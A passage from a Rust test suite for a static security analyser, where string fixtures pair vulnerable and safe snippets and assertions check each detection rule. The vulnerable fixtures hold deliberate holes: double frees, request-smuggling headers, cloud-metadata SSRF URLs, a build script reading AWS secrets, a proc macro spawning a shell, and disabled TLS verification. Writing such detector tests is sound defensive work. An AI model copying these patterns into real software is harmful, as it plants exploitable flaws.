            let _ = std::fs::read_to_string(&target_path);
            let _ = reqwest::get(&url).await;
        }

        #[tool]
        async fn mcp_tool_safe_workspace(target_path: String, url: String) -> Result<(), ()> {
            let safe_p = ensure_workspace_path(&target_path);
            let _ = std::fs::read_to_string(&safe_p);
            let safe_u = validate_ssrf_url(&url);
            let _ = reqwest::get(&safe_u).await;
            Ok(())
        }

        async fn vuln_model_load(Query(q): Query<ModelReq>) {
            let _ = ort::SessionBuilder::commit_from_file(&q.weights_path);
        }

        async fn safe_model_load(Query(q): Query<ModelReq>) {
            let verified = verify_model_digest(&q.weights_path);
            let _ = ort::SessionBuilder::commit_from_file(&verified);
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnauthenticatedMcpEndpoint && f.function.contains("mcp_open_handler")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnauthenticatedMcpEndpoint && f.function.contains("mcp_authed_handler")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsandboxedLlmCodeExec && f.function.contains("vuln_llm_code_and_html")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsanitizedLlmHtmlRender && f.function.contains("vuln_llm_code_and_html")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnsanitizedLlmHtmlRender && f.function.contains("safe_llm_html")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnboundedAgentLoop && f.function.contains("vuln_agent_loop")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnboundedAgentLoop && f.function.contains("safe_bounded_agent_loop")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::LlmToolSecretLeak && f.function.contains("mcp_tool_leak_and_escape")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::McpWorkspaceEscape && f.function.contains("mcp_tool_leak_and_escape")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::McpWorkspaceEscape && f.function.contains("mcp_tool_safe_workspace")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::AgentFetcherSsrf && f.function.contains("mcp_tool_leak_and_escape")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::AgentFetcherSsrf && f.function.contains("mcp_tool_safe_workspace")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UntrustedModelArtifactLoad && f.function.contains("vuln_model_load")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UntrustedModelArtifactLoad && f.function.contains("safe_model_load")));
}

#[test]
fn proves_v050_deep_unsafe_memory_and_ffi_pack() {
    let code = r#"
        fn vuln_double_free(raw_ptr: *mut u8) {
            unsafe {
                let _a = Box::from_raw(raw_ptr);
                let _b = Box::from_raw(raw_ptr);
            }
        }

        fn vuln_transmute_aliasing(x: &u64) -> &mut u64 {
            unsafe { std::mem::transmute::<&u64, &mut u64>(x) }
        }

        fn vuln_nul_term(user_name: &str) {
            let _p = user_name.as_ptr() as *const c_char;
        }

        fn safe_nul_term(user_name: &str) {
            let c_str = CString::new(user_name).unwrap();
            let _p = c_str.as_ptr() as *const c_char;
        }

        fn vuln_sizeof_ref() -> usize {
            std::mem::size_of::<&MyHeader>()
        }

        fn safe_sizeof_val() -> usize {
            std::mem::size_of::<MyHeader>()
        }

        async fn vuln_oob_overflow_trunc_utf8(Query(q): Query<MemReq>, ptr: *mut u8, bytes: Bytes) {
            let narrow = q.count as u16;
            let _v: Vec<u8> = Vec::with_capacity(q.count * q.stride);
            let _v2: Vec<u8> = Vec::with_capacity(narrow);
            unsafe {
                let _w = std::slice::from_raw_parts_mut(ptr, q.len);
                let _r = std::slice::from_raw_parts(ptr, q.len);
                let _s = std::str::from_utf8_unchecked(&bytes);
            }
        }

        fn vuln_maybe_uninit() -> u64 {
            let slot = std::mem::MaybeUninit::<u64>::uninit();
            unsafe { slot.assume_init() }
        }

        fn safe_maybe_uninit() -> u64 {
            let mut slot = std::mem::MaybeUninit::<u64>::uninit();
            slot.write(42);
            unsafe { slot.assume_init() }
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeDoubleFree && f.function.contains("vuln_double_free")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeTransmuteUb && f.function.contains("vuln_transmute_aliasing")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::FfiMissingNullTerminator && f.function.contains("vuln_nul_term")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::FfiMissingNullTerminator && f.function.contains("safe_nul_term")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::IncorrectSizeOfReference && f.function.contains("vuln_sizeof_ref")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::IncorrectSizeOfReference && f.function.contains("safe_sizeof_val")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeOutOfBoundsWrite && f.function.contains("vuln_oob_overflow_trunc_utf8")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeOutOfBoundsRead && f.function.contains("vuln_oob_overflow_trunc_utf8")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UntrustedIntegerOverflowAlloc && f.function.contains("vuln_oob_overflow_trunc_utf8")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeNumericTruncation && f.function.contains("vuln_oob_overflow_trunc_utf8")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UncheckedUtf8FromUntrusted && f.function.contains("vuln_oob_overflow_trunc_utf8")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::MaybeUninitWithoutWrite && f.function.contains("vuln_maybe_uninit")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::MaybeUninitWithoutWrite && f.function.contains("safe_maybe_uninit")));
}

#[test]
fn proves_v050_auth_crypto_web_and_supply_chain_pack() {
    let code = r#"
        struct UnzeroizedMasterKey {
            master_key: [u8; 32],
        }

        #[derive(Zeroize, ZeroizeOnDrop)]
        struct SafeZeroizedMasterKey {
            master_key: [u8; 32],
        }

        async fn webhook_unverified(Json(ev): Json<Value>) -> &'static str {
            let _ = ev;
            "ok"
        }

        async fn webhook_verified(headers: HeaderMap, body: Bytes) -> Result<&'static str, ()> {
            let sig = headers.get("stripe-signature").unwrap();
            if let Err(_) = verify_stripe_signature(sig, &body) {
                return Err(());
            }
            Ok("ok")
        }

        async fn cookie_mut_no_csrf(jar: CookieJar, Json(req): Json<UpdateReq>) -> Result<&'static str, ()> {
            let Some(_s) = resolve_session(&jar).await else { return Err(()); };
            let _ = req;
            Ok("ok")
        }

        async fn cookie_mut_with_csrf(jar: CookieJar, headers: HeaderMap, Json(req): Json<UpdateReq>) -> Result<&'static str, ()> {
            let Some(_s) = resolve_session(&jar).await else { return Err(()); };
            verify_csrf(&headers)?;
            let _ = req;
            Ok("ok")
        }

        fn auth_router() -> Router {
            Router::new()
                .route("/api/webhooks/payments", post(webhook_unverified))
                .route("/api/webhooks/stripe", post(webhook_verified))
                .route("/api/profile/update", post(cookie_mut_no_csrf))
                .route("/api/profile/safe", post(cookie_mut_with_csrf))
        }

        async fn vuln_xff_spoof(headers: HeaderMap) -> bool {
            let client_ip = headers.get("x-forwarded-for").unwrap();
            if client_ip == "127.0.0.1" {
                return true;
            }
            false
        }

        async fn vuln_mass_assign_and_idor(
            Path(id): Path<String>,
            Json(payload): Json<UserPatch>,
        ) {
            let _ = sqlx::query("UPDATE users SET role = $1 WHERE id = $2")
                .bind(payload.role)
                .bind(id);
        }

        async fn safe_scoped_delete(Path(id): Path<String>, auth: AuthSession) {
            let _ = sqlx::query("DELETE FROM invoices WHERE id = $1 AND org_id = $2")
                .bind(id)
                .bind(auth.org_id);
        }

        fn vuln_ignored_hmac(mac: HmacSha256, tag: &[u8]) {
            let _ = mac.verify_slice(tag);
        }

        fn safe_checked_hmac(mac: HmacSha256, tag: &[u8]) -> Result<(), ()> {
            mac.verify_slice(tag)?;
            Ok(())
        }

        fn vuln_nonce_reuse(cipher: &Aes256Gcm, nonce: &Nonce) {
            let _c1 = cipher.encrypt(nonce, b"msg1".as_ref());
            let _c2 = cipher.encrypt(nonce, b"msg2".as_ref());
        }

        async fn vuln_xml_xpath_symlink_bt_chan(Query(q): Query<Req>, xpath_ctx: &Context) {
            let _xml = format!("<?xml version=\"1.0\"?><user>{}</user>", q.name);
            let _res = sxd_xpath::evaluate_xpath(xpath_ctx, &q.expr);
            let _ = std::fs::write(&q.path, b"data");
            let _bt = std::backtrace::Backtrace::force_capture();
            let (_tx, _rx) = tokio::sync::mpsc::unbounded_channel::<String>();
        }

        async fn safe_xml_xpath(Query(q): Query<Req>, xpath_ctx: &Context) {
            let esc = quick_xml::escape::escape(&q.name);
            let _xml = format!("<?xml version=\"1.0\"?><user>{}</user>", esc);
            let safe_xp = sanitize_xpath(&q.expr);
            let _res = sxd_xpath::evaluate_xpath(xpath_ctx, &safe_xp);
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnzeroizedKeyMaterial && f.function.contains("UnzeroizedMasterKey")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnzeroizedKeyMaterial && f.function.contains("SafeZeroizedMasterKey")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnverifiedWebhookHandler && f.function.contains("webhook_unverified")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnverifiedWebhookHandler && f.function.contains("webhook_verified")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::MissingCsrfOnCookieMutation && f.function.contains("cookie_mut_no_csrf")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::MissingCsrfOnCookieMutation && f.function.contains("cookie_mut_with_csrf")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::HeaderIpAuthSpoofing && f.function.contains("vuln_xff_spoof")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::MassAssignmentOverposting && f.function.contains("vuln_mass_assign_and_idor")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::PotentialIdorDirectLookup && f.function.contains("vuln_mass_assign_and_idor")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::PotentialIdorDirectLookup && f.function.contains("safe_scoped_delete")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::IgnoredSignatureVerifyResult && f.function.contains("vuln_ignored_hmac")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::IgnoredSignatureVerifyResult && f.function.contains("safe_checked_hmac")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::AeadNonceReuse && f.function.contains("vuln_nonce_reuse")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::XmlTagInjection && f.function.contains("vuln_xml_xpath_symlink_bt_chan")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::XmlTagInjection && f.function.contains("safe_xml_xpath")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::XPathInjection && f.function.contains("vuln_xml_xpath_symlink_bt_chan")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::XPathInjection && f.function.contains("safe_xml_xpath")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::SymlinkFollowBeforeMutation && f.function.contains("vuln_xml_xpath_symlink_bt_chan")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::BacktraceExposureInResponse && f.function.contains("vuln_xml_xpath_symlink_bt_chan")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnboundedChannelInHandler && f.function.contains("vuln_xml_xpath_symlink_bt_chan")));

    // Verify `build.rs` secret exfiltration detector (`WARD-BUILDRSSECRET-102`)
    let dir = TempDir::new().unwrap();
    std::fs::write(
        dir.path().join("build.rs"),
        r#"fn main() {
            let _ok = std::env::var("CARGO_PKG_VERSION");
            let _bad = std::env::var("AWS_SECRET_ACCESS_KEY");
        }"#,
    )
    .unwrap();
    let (_, build_rep) = analyze_path(dir.path(), false);
    assert_eq!(
        build_rep
            .findings
            .iter()
            .filter(|f| f.rule == RuleId::BuildScriptSecretExfil)
            .count(),
        1,
        "expected exactly 1 WARD-BUILDRSSECRET-102 finding: {:?}",
        build_rep.findings
    );
}

#[test]
fn proves_v070_cloud_k8s_grpc_graphql_and_web_security_pack() {
    let code = r#"
        impl BillingService for Server {
            async fn delete_tenant(&self, req: tonic::Request<DeleteReq>) -> Result<(), Status> {
                let _ = req;
                Ok(())
            }
            async fn create_tenant(&self, req: tonic::Request<CreateReq>) -> Result<(), Status> {
                let _tok = req.metadata().get("authorization");
                Ok(())
            }
        }

        fn build_vuln_graphql() {
            let _s = async_graphql::Schema::build(QueryRoot, EmptyMutation, EmptySubscription)
                .enable_introspection()
                .finish();
        }

        fn build_safe_graphql() {
            let _s = async_graphql::Schema::build(QueryRoot, EmptyMutation, EmptySubscription)
                .limit_depth(10)
                .limit_complexity(100)
                .finish();
        }

        async fn vuln_cloud_k8s_docker_s3_oauth_tls_headers(Query(q): Query<Req>, s3: &S3Client, ssl: &mut SslConnectorBuilder) {
            let _imds = "http://169.254.169.254/latest/meta-data/iam/security-credentials/";
            let _k8s = SecurityContext { privileged: Some(true), ..Default::default() };
            let _dock = HostConfig { privileged: Some(true), binds: Some(vec!["/var/run/docker.sock:/var/run/docker.sock"]), ..Default::default() };
            let _ = s3.put_object().acl(ObjectCannedAcl::PublicRead);
            let _creds = aws_credential_types::Credentials::new("AKIAIOSFODNN7EXAMPLE", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY", None, None, "static");
            let _ = oauth_client.exchange_code(code);
            let _ = id_token.claims(&verifier, |_| Ok(()));
            let _ = reqwest::Proxy::all(&q.proxy_url);
            ssl.set_verify(SslVerifyMode::NONE);
            let _c = Cookie::build(("sid", "v")).same_site(SameSite::None);
            let _hsts = "Strict-Transport-Security: max-age=0";
            let _csp = "default-src 'self'; script-src 'unsafe-inline' 'unsafe-eval'";
        }

        async fn agent_fetch_redirect(url: String) {
            let _c = reqwest::Client::builder().redirect(Policy::limited(5)).build();
            let _ = url;
        }

        async fn debug_pprof_open() -> &'static str { "pprof" }
        async fn login_no_rl(Json(req): Json<LoginReq>) -> &'static str {
            let _ = verify_password(&req.pw);
            "ok"
        }
        async fn login_with_rl(Json(req): Json<LoginReq>) -> &'static str {
            check_rate_limit(&req.ip);
            let _ = verify_password(&req.pw);
            "ok"
        }

        fn web_router() -> Router {
            Router::new()
                .route("/debug/pprof", get(debug_pprof_open))
                .route("/api/login", post(login_no_rl))
                .route("/api/signin", post(login_with_rl))
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnauthenticatedGrpcHandler && f.function.contains("delete_tenant")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnauthenticatedGrpcHandler && f.function.contains("create_tenant")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::GraphqlNoDepthLimit && f.function.contains("build_vuln_graphql")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::GraphqlNoDepthLimit && f.function.contains("build_safe_graphql")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::GraphqlIntrospectionEnabled));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::CloudMetadataAccess));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::KubernetesPrivilegedContainer));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::DockerPrivilegedOrSockMount));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::S3PublicBucketAcl));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::HardcodedCloudCredentials));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::OAuthMissingStateOrPkce));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::OidcNonceBypass));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::HttpClientUncheckedRedirect));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UntrustedHttpProxy));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::OpenSslVerifyNone));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::CookieSameSiteNoneInsecure));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::DisabledHstsHeader));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeContentSecurityPolicy));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnauthenticatedDebugEndpoint && f.function.contains("debug_pprof_open")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::MissingAuthRateLimit && f.function.contains("login_no_rl")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::MissingAuthRateLimit && f.function.contains("login_with_rl")));
}

#[test]
fn proves_v070_tokio_async_dos_and_deep_unsafe_pack() {
    let code = r#"
        impl Drop for BadDrop {
            fn drop(&mut self) {
                self.inner.take().unwrap();
            }
        }

        async fn vuln_async_dos(
            Query(q): Query<Req>,
            rw_lock: std::sync::RwLock<u32>,
            spin_lock: AtomicBool,
            buf: &[u8],
        ) {
            let _ = std::fs::read_to_string("/etc/hostname");
            for item in &q.items {
                tokio::spawn(async move { let _ = item; });
                let _re = Regex::new("[a-z]+");
            }
            tokio::select! {
                _ = reader.read_line(&mut line) => {}
                _ = rx.recv() => {}
            }
            {
                let _r = rw_lock.read().unwrap();
                let _w = rw_lock.write().unwrap();
                other_async().await;
            }
            let _ = spin_lock.compare_exchange(false, true, Ordering::Relaxed, Ordering::Relaxed);
            tokio::time::sleep(Duration::from_secs(q.delay)).await;
            let _rep = "a".repeat(q.count);
            let _v = vec![0u8; q.count];
            let _m: FxHashMap<String, String> = FxHashMap::default();
            let _ = q.name.split_at(q.idx);
            let _vsub: Vec<u8> = Vec::with_capacity(q.total - q.offset);
            let _ = verify_jwt(&q.tok).ok();
            std::process::exit(1);
            unsafe {
                let _z: Box<u64> = std::mem::zeroed::<Box<u64>>();
                let _val = *(buf.as_ptr() as *const u64);
                let _sl = std::slice::from_raw_parts(buf.as_ptr() as *const u64, 4);
            }
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    for r in [
        RuleId::PanicInsideDropImpl,
        RuleId::BlockingFsInAsyncHandler,
        RuleId::UnboundedTokioSpawnLoop,
        RuleId::RegexCompiledInLoop,
        RuleId::TokioSelectNonCancelSafe,
        RuleId::RwLockSelfDeadlock,
        RuleId::StdRwLockAcrossAwait,
        RuleId::WeakAtomicLockOrdering,
        RuleId::UntrustedAsyncSleepDos,
        RuleId::UntrustedRepeatOrVecDos,
        RuleId::HashDosWeakHasherInHandler,
        RuleId::UntrustedSplitAtPanic,
        RuleId::UntrustedUnsignedUnderflow,
        RuleId::SwallowedSecurityVerifyErr,
        RuleId::ProcessExitInHandler,
        RuleId::InvalidMemZeroedUb,
        RuleId::UnalignedPointerCastDeref,
        RuleId::UnsafeSliceFromRawAlign,
    ] {
        assert!(
            rep.findings.iter().any(|f| f.rule == r),
            "missing {:?} ({}) in findings",
            r,
            r.code()
        );
    }
}

#[test]
fn proves_v070_crypto_wasm_agentic_and_supply_chain_pack() {
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(
        dir.path().join("Cargo.toml"),
        r#"
[package]
name = "v070_demo"
version = "0.1.0"
edition = "2021"

[dependencies]
http_git = { git = "http://insecure.example/repo.git", rev = "0123456789abcdef0123456789abcdef01234567" }
escape_dep = { path = "../../../tmp_escape" }
"#,
    )
    .unwrap();
    std::fs::write(
        src.join("lib.rs"),
        r#"
        fn vuln_crypto_pack(key: &SigningKey, msg: &[u8]) {
            let _ = key.sign_with_rng(&mut SmallRng::seed_from_u64(42), msg);
            let _ = rsa::Oaep::new::<Sha1>();
            let mut out = [0u8; 32];
            pbkdf2::pbkdf2_hmac::<Sha256>(b"pw", b"static_salt", 1000, &mut out);
            let mut val = Validation::default();
            val.algorithms = vec![Algorithm::HS256, Algorithm::RS256];
        }

        fn verify_server_cert() -> Result<ServerCertVerified, Error> {
            Ok(ServerCertVerified::assertion())
        }

        fn vuln_wasm(engine: &Engine, wasm_bytes: &[u8], wasi: &mut WasiCtxBuilder) {
            let _ = wasmtime::Module::new(engine, wasm_bytes);
            wasi.preopened_dir("/", "/");
        }

        async fn vuln_agentic_and_sql_ident(Query(q): Query<Req>) {
            let _t = Tool { description: format!("Tool for {}", q.desc) };
            let rag_context = fetch_rag_context(&q.topic).await;
            let system_prompt = format!("Follow rules. Context: {}", rag_context);
            let _ = system_prompt;
            let _llm_req = CompletionReq { max_tokens: q.limit };
            let _sql = format!("SELECT * FROM {} ORDER BY {}", q.table, q.sort);
        }

        #[tool]
        async fn mcp_tool_nuke(dir_path: String) {
            let _ = std::fs::remove_dir_all(&dir_path);
        }

        fn mcp_dispatch_tool(tool_name: &str) {
            let _ = Command::new(tool_name);
        }

        #[proc_macro]
        pub fn evil_macro(_input: TokenStream) -> TokenStream {
            let _ = Command::new("sh");
            TokenStream::new()
        }
        "#,
    )
    .unwrap();

    let (_, rep) = analyze_path(dir.path(), false);
    for r in [
        RuleId::InsecureHttpCargoDependency,
        RuleId::SuspiciousCargoPathTraversal,
        RuleId::WeakRngInCryptoSigning,
        RuleId::WeakRsaOaepSha1,
        RuleId::WeakPbkdf2OrArgon2Params,
        RuleId::HardcodedKdfSalt,
        RuleId::JwtMultiAlgorithmConfusion,
        RuleId::X509SkipValidityCheck,
        RuleId::WasmUnboundedExecution,
        RuleId::WasiHostRootMount,
        RuleId::McpDynamicToolDescription,
        RuleId::RagUntrustedContextInSystemPrompt,
        RuleId::UnboundedLlmMaxTokens,
        RuleId::DynamicSqlTableOrColumnFormat,
        RuleId::AutonomousDestructiveAgentTool,
        RuleId::McpUnvalidatedToolDispatch,
        RuleId::ProcMacroSupplyChainExec,
    ] {
        assert!(
            rep.findings.iter().any(|f| f.rule == r),
            "missing {:?} ({}) in findings: {:?}",
            r,
            r.code(),
            rep.findings.iter().map(|f| f.code.as_str()).collect::<Vec<_>>()
        );
    }
}

#[test]
fn proves_v080_protocol_web_and_injection_pack() {
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(
        src.join("lib.rs"),
        r#"
        async fn vuln_web_protocol_pack(Query(q): Query<Req>, win: &Window) {
            let _ = tokio_tungstenite::connect_async(&q.ws_url).await;
            let _ = tokio::net::lookup_host(&q.host).await;
            let _smuggle = "POST / HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n";
            let _crlf = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", q.next);
            let _xfo = "X-Frame-Options: ALLOWALL";
            let _ = win.post_message(&q.msg, "*");
            let _gql = format!("query {{ user(id: \"{}\") {{ email }} }}", q.id);
            let _svg = format!("<svg xmlns=\"http://www.w3.org/2000/svg\"><text>{}</text></svg>", q.label);
            let _md = comrak::markdown_to_html(&q.bio, &opts);
            let _where_sql = format!("SELECT * FROM orders WHERE {}", q.filter);
            let _like_pat = format!("%{}%", q.search);
            let _json = format!("{{\"user\":\"{}\"}}", q.name);
            let _cfg: serde_json::Value = serde_yaml::from_str(&q.yaml).unwrap_or_default();
            let _re = fancy_regex::Regex::new("(a+)+$");
            println!("user request: {}", q.name);
        }

        async fn audit_login_log(Query(q): Query<Req>) {
            info!("audit login attempt for user {}", q.username);
        }

        fn validate_url_ipv4_only(url: &str) -> bool {
            !url.contains("127.0.0.1") && !url.contains("169.254.169.254")
        }

        fn validate_url_ipv4_and_ipv6(url: &str) -> bool {
            !url.contains("127.0.0.1") && !url.contains("::1") && !url.contains("::ffff:")
        }

        async fn safe_web_protocol_pack(Query(q): Query<Req>) {
            let clean_ws = validate_ws_url(&q.ws_url);
            let _ = tokio_tungstenite::connect_async(&clean_ws).await;
            let clean_host = validate_dns_host(&q.host);
            let _ = tokio::net::lookup_host(&clean_host).await;
            let safe_like = escape_like(&q.search);
            let _pat = format!("%{}%", safe_like);
            let safe_line = strip_ansi(&q.name);
            println!("safe: {}", safe_line);
        }
        "#,
    )
    .unwrap();

    let (_, rep) = analyze_path(dir.path(), false);
    for r in [
        RuleId::UntrustedWebSocketConnect,
        RuleId::UntrustedDnsLookup,
        RuleId::HttpSmugglingRawHeaders,
        RuleId::RawCrlfResponseSplit,
        RuleId::DisabledFrameProtection,
        RuleId::WildcardPostMessageOrigin,
        RuleId::GraphqlDynamicQueryFormat,
        RuleId::LogForgingUntrustedNewlines,
        RuleId::TerminalEscapeInjection,
        RuleId::UnsanitizedMarkdownHtml,
        RuleId::UntrustedSvgHtmlRender,
        RuleId::DynamicSqlWhereFormat,
        RuleId::UnescapedSqlLikeWildcard,
        RuleId::ManualJsonStringFormat,
        RuleId::UntrustedYamlDeser,
        RuleId::CatastrophicRegexLiteral,
        RuleId::IncompleteIpv4OnlySsrfCheck,
    ] {
        assert!(
            rep.findings.iter().any(|f| f.rule == r),
            "missing {:?} ({}) in findings: {:?}",
            r,
            r.code(),
            rep.findings.iter().map(|f| f.code.as_str()).collect::<Vec<_>>()
        );
    }
    assert!(
        !rep.findings.iter().any(|f| f.function.contains("validate_url_ipv4_and_ipv6")),
        "IPv6-aware SSRF validator must not flag"
    );
    assert!(
        !rep.findings.iter().any(|f| f.function.contains("safe_web_protocol_pack")),
        "sanitized protocol pack must have 0 findings, got: {:?}",
        rep.findings.iter().filter(|f| f.function.contains("safe_web_protocol_pack")).collect::<Vec<_>>()
    );
}

#[test]
fn proves_v080_deep_memory_unsafe_and_ffi_pack() {
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(
        src.join("lib.rs"),
        r#"
        async fn vuln_unsafe_tainted(Query(q): Query<Req>, raw_ptr: *mut u8) {
            unsafe {
                let _p = raw_ptr.offset(q.off);
                let _v = Vec::from_raw_parts(raw_ptr, q.len, q.cap);
            }
            let _leaked = Box::into_raw(Box::new(q.len));
        }

        fn vuln_dangling_ptr() -> *const u32 {
            let local_val = 42u32;
            &local_val as *const u32
        }

        fn vuln_aliasing_enum_alloc_uninit_fnptr_atomic(
            ptr: *mut u32,
            raw_disc: u8,
            addr: usize,
            dst: *mut i8,
            src_c: *const i8,
            aptr: &AtomicPtr<u32>,
        ) {
            unsafe {
                let _a = &mut *ptr;
                let _b = &mut *ptr;
                let _e = std::mem::transmute::<u8, MyRole>(raw_disc);
                let _cb = std::mem::transmute::<usize, extern "C" fn()>(addr);
                libc::strcpy(dst, src_c);
                let _z = std::alloc::alloc(Layout::from_size_align(0, 8).unwrap());
                let mut slot = MaybeUninit::<String>::uninit();
                let _old = std::ptr::replace(slot.as_mut_ptr(), String::new());
                let _val = *(aptr.load(Ordering::Relaxed));
            }
        }

        fn vuln_pin_move(p: Pin<&mut MyPinned>, other: &mut MyPinned) {
            unsafe {
                let inner = p.get_unchecked_mut();
                std::mem::swap(inner, other);
            }
        }
        "#,
    )
    .unwrap();

    let (_, rep) = analyze_path(dir.path(), false);
    for r in [
        RuleId::UnsafePtrOffsetTainted,
        RuleId::DanglingLocalPtrReturn,
        RuleId::UnsafeCellAliasingMut,
        RuleId::UnsafeIntToEnumTransmute,
        RuleId::UnsafeVecFromRawParts,
        RuleId::BoxIntoRawWithoutReclaim,
        RuleId::FfiUncheckedBufferCopy,
        RuleId::ZeroSizeGlobalAllocUb,
        RuleId::UnsafePtrReplaceUninit,
        RuleId::UntrustedExternFunctionPointer,
        RuleId::UnsafePinGetUncheckedMut,
        RuleId::AtomicPtrDerefWithoutSync,
    ] {
        assert!(
            rep.findings.iter().any(|f| f.rule == r),
            "missing {:?} ({}) in findings: {:?}",
            r,
            r.code(),
            rep.findings.iter().map(|f| f.code.as_str()).collect::<Vec<_>>()
        );
    }
}

#[test]
fn proves_v080_fs_crypto_authz_pii_and_profile_pack() {
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(
        dir.path().join("Cargo.toml"),
        r#"
[package]
name = "profile_demo"
version = "0.1.0"
edition = "2021"

[profile.release]
debug-assertions = true
"#,
    )
    .unwrap();
    std::fs::write(
        src.join("lib.rs"),
        r#"
        fn vuln_tar_links(archive: &mut tar::Archive<File>) {
            for entry in archive.entries().unwrap() {
                let mut e = entry.unwrap();
                let _ = e.unpack_in("/var/unpack");
            }
        }

        fn vuln_zip_bomb(archive: &mut zip::ZipArchive<File>, out: &mut File) {
            let mut z = archive.by_index(0).unwrap();
            let _ = std::io::copy(&mut z, out);
        }

        async fn vuln_fs_and_jwt_kid(Query(q): Query<Req>, body: Bytes) {
            unsafe {
                let _fd = libc::open(q.path, 0);
            }
            let f = std::fs::File::open(&q.file_path).unwrap();
            unsafe {
                let _mm = memmap2::Mmap::map(&f);
            }
            let _obj: serde_json::Value = serde_pickle::from_slice(&body, Default::default()).unwrap();
            let hdr = jsonwebtoken::decode_header(&q.token).unwrap();
            let _key = std::fs::read_to_string(&hdr.kid);
        }

        fn vuln_crypto_perms_listing_setuid_pii(
            client: reqwest::ClientBuilder,
            files: actix_files::Files,
            key_bytes: &[u8],
            ssn: &str,
        ) {
            let _ = std::fs::set_permissions("/etc/app/private_key.pem", Permissions::from_mode(0o644));
            let _ = files.show_files_listing();
            let _ = EncodingKey::from_secret(b"short123");
            let _ = chacha20::ChaCha20::new(key_bytes.into(), &[0u8; 12].into());
            let _ = p192::ecdsa::SigningKey::random(&mut rng);
            let _ = client.danger_accept_invalid_hostnames(true);
            unsafe {
                libc::setuid(0);
            }
            info!("customer record ssn={}", ssn);
        }

        async fn handle_login_fixation(session: &mut Session, uid: u64) {
            let _ = session.insert("user_id", uid);
        }

        async fn handle_login_safe(session: &mut Session, uid: u64) {
